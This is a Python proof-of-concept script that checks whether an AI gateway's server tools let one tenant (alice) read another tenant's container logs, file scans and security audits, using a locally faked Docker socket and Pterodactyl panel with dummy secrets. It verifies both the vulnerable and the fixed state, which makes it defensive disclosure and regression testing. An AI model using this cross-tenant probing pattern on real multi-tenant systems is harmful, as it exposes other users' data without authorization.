#!/usr/bin/env python3
"""Cross-tenant access-control PoC for the HexAI gateway server_* tools.

Starts a fake Docker API unix socket (with an alice container, a bob container
and an unrelated mysql container) plus a fake Pterodactyl panel that only
authorizes alice, then calls ai_gateway.app.tools.execute_server_tool() as
alice with alice's panel token.

  --expect vulnerable   prove alice can read bob/mysql containers and logs
  --expect fixed        prove the fix denies bob/mysql and still serves alice
"""

import argparse
import asyncio
import json
import os
import socketserver
import sys
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

REPO = Path(__file__).resolve().parent.parent
ALICE = "11111111-1111-4111-8111-111111111111"
BOB = "22222222-2222-4222-8222-222222222222"
ALICE_LOG = "ALICE_CONSOLE line one\n"
BOB_LOG = "BOB_TOP_SECRET database_password=hunter2\n"
MYSQL_LOG = "MYSQL_ROOT_LOG reset token=abc123\n"


class DockerHandler(socketserver.BaseRequestHandler):
    def _send(self, status: str, body: bytes, ctype: str = "application/json") -> None:
        head = (
            f"HTTP/1.1 {status}\r\n"
            f"Content-Type: {ctype}\r\n"
            f"Content-Length: {len(body)}\r\n"
            "Connection: close\r\n\r\n"
        ).encode()
        self.request.sendall(head + body)

    def handle(self) -> None:
        data = b""
        while b"\r\n\r\n" not in data:
            chunk = self.request.recv(65536)
            if not chunk:
                return
            data += chunk
        request_line = data.split(b"\r\n", 1)[0].decode("latin-1")
        parts = request_line.split(" ")
        path = parts[1] if len(parts) >= 2 else "/"

        if path.startswith("/containers/json"):
            body = [
                {
                    "Id": "cid-alice",
                    "Names": ["/" + ALICE],
                    "Labels": {"PterodactylServerUUID": ALICE},
                    "Image": "alice-image",
                    "State": "running",
                    "Status": "Up",
                    "Ports": [],
                },
                {
                    "Id": "cid-bob",
                    "Names": ["/" + BOB],
                    "Labels": {"PterodactylServerUUID": BOB},
                    "Image": "bob-image",
                    "State": "running",
                    "Status": "Up",
                    "Ports": [],
                },
                {
                    "Id": "cid-mysql",
                    "Names": ["/mysql"],
                    "Labels": {},
                    "Image": "mysql:8",
                    "State": "running",
                    "Status": "Up",
                    "Ports": [],
                },
            ]
            self._send("200 OK", json.dumps(body).encode())
            return

        container = None
        if path.startswith("/containers/cid-alice/"):
            container = "alice"
        elif path.startswith("/containers/cid-bob/"):
            container = "bob"
        elif path.startswith("/containers/cid-mysql/"):
            container = "mysql"

        if container and path.split("?")[0].endswith("/json"):
            label_uuid = {"alice": ALICE, "bob": BOB}.get(container, "")
            body = {
                "Id": "cid-" + container,
                "Name": "/" + (ALICE if container == "alice" else BOB if container == "bob" else "mysql"),
                "RestartCount": 0,
                "State": {"Status": "running", "Running": True, "OOMKilled": False, "ExitCode": 0},
                "Config": {"Image": container + "-image", "Labels": ({"PterodactylServerUUID": label_uuid} if label_uuid else {})},
                "NetworkSettings": {"Ports": {}},
            }
            self._send("200 OK", json.dumps(body).encode())
            return

        if container and "/stats" in path:
            body = {
                "cpu_stats": {"cpu_usage": {"total_usage": 0}, "system_cpu_usage": 0},
                "precpu_stats": {"cpu_usage": {"total_usage": 0}, "system_cpu_usage": 0},
                "memory_stats": {"usage": 0, "limit": 0},
            }
            self._send("200 OK", json.dumps(body).encode())
            return

        if container and "/logs" in path:
            payload = {"alice": ALICE_LOG, "bob": BOB_LOG, "mysql": MYSQL_LOG}[container]
            self._send("200 OK", payload.encode(), "application/octet-stream")
            return

        self._send("404 Not Found", b'{"message":"not found"}')


class PanelHandler(BaseHTTPRequestHandler):
    def log_message(self, *_args) -> None:
        pass

    def _json(self, status: int, payload: dict) -> None:
        body = json.dumps(payload).encode()
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self) -> None:
        if self.headers.get("Authorization") != "Bearer alice-token":
            self._json(401, {"errors": [{"code": "Unauthorized"}]})
            return
        path = self.path.split("?")[0]
        if path == "/api/client/account":
            self._json(200, {"object": "user", "attributes": {"id": 5, "root_admin": False, "username": "alice"}})
            return
        if path == "/api/client":
            self._json(
                200,
                {
                    "object": "list",
                    "data": [
                        {
                            "object": "server",
                            "attributes": {"uuid": ALICE, "identifier": ALICE[:8], "name": "alice-server"},
                        }
                    ],
                    "meta": {"pagination": {"total": 1, "count": 1, "per_page": 100, "current_page": 1, "total_pages": 1}},
                },
            )
            return
        if path == "/api/client/servers/" + ALICE:
            self._json(200, {"object": "server", "attributes": {"uuid": ALICE, "name": "alice-server"}})
            return
        self._json(404, {"errors": [{"code": "NotFoundHttpException", "status": 404, "detail": "not found"}]})


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--expect", choices=["vulnerable", "fixed"], default="vulnerable")
    args = parser.parse_args()

    workdir = Path(tempfile.mkdtemp(prefix="hexai-poc-"))
    volumes = workdir / "volumes"
    (volumes / ALICE).mkdir(parents=True)
    (volumes / BOB).mkdir(parents=True)
    (volumes / ALICE / "server.properties").write_text("motd=alice\n")
    (volumes / BOB / "secret.env").write_text("DB_PASSWORD=hunter2\n")

    sock_path = workdir / "docker.sock"
    docker_server = socketserver.ThreadingUnixStreamServer(str(sock_path), DockerHandler)
    docker_server.daemon_threads = True
    threading.Thread(target=docker_server.serve_forever, daemon=True).start()

    panel = ThreadingHTTPServer(("127.0.0.1", 0), PanelHandler)
    threading.Thread(target=panel.serve_forever, daemon=True).start()
    panel_url = f"http://127.0.0.1:{panel.server_address[1]}"

    os.environ["AI_DOCKER_SOCKET"] = str(sock_path)
    os.environ["AI_PTERO_VOLUMES_DIR"] = str(volumes)
    os.environ["AI_PANEL_URL"] = panel_url
    os.environ["AI_PANEL_HOST"] = ""
    os.environ["AI_DATA_DIR"] = str(workdir / "data")
    os.environ["AI_SHARED_SECRET"] = "poc-secret"

    sys.path.insert(0, str(REPO / "ai_gateway"))
    from app import tools

    def call(name: str, arguments: dict) -> str:
        return asyncio.run(tools.execute_server_tool("alice", "session1234", name, arguments, "alice-token"))

    results = {
        "server_list": call("server_list", {}),
        "server_status_all": call("server_status", {}),
        "server_logs_alice": call("server_logs", {"uuid": ALICE}),
        "server_logs_bob": call("server_logs", {"uuid": BOB}),
        "server_logs_mysql": call("server_logs", {"uuid": "mysql"}),
        "server_scan_bob": call("server_scan_files", {"uuid": BOB}),
        "server_audit_bob": call("server_security_audit", {"uuid": BOB, "max_files": 50}),
    }

    for key, value in results.items():
        print(f"--- {key} ---")
        print(value[:1200])

    leaks = {
        "bob_logs": BOB_LOG.strip() in results["server_logs_bob"],
        "mysql_logs": MYSQL_LOG.strip() in results["server_logs_mysql"],
        "bob_in_list": BOB in results["server_list"],
        "bob_in_status": BOB in results["server_status_all"],
        "bob_scan": "secret.env" in results["server_scan_bob"],
        "bob_audit": BOB_LOG.strip() in results["server_audit_bob"],
        "alice_ok": ALICE_LOG.strip() in results["server_logs_alice"],
    }
    print("--- verdict ---")
    print(json.dumps(leaks, indent=2))

    panel.shutdown()
    docker_server.shutdown()

    if args.expect == "vulnerable":
        ok = leaks["bob_logs"] and leaks["mysql_logs"] and leaks["bob_in_list"] and leaks["bob_in_status"] and leaks["alice_ok"]
        print("VULNERABLE" if ok else "NOT VULNERABLE")
        return 0 if ok else 1

    ok = (
        leaks["alice_ok"]
        and not leaks["bob_logs"]
        and not leaks["mysql_logs"]
        and not leaks["bob_in_list"]
        and not leaks["bob_in_status"]
        and not leaks["bob_scan"]
        and not leaks["bob_audit"]
    )
    print("FIXED" if ok else "STILL VULNERABLE")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
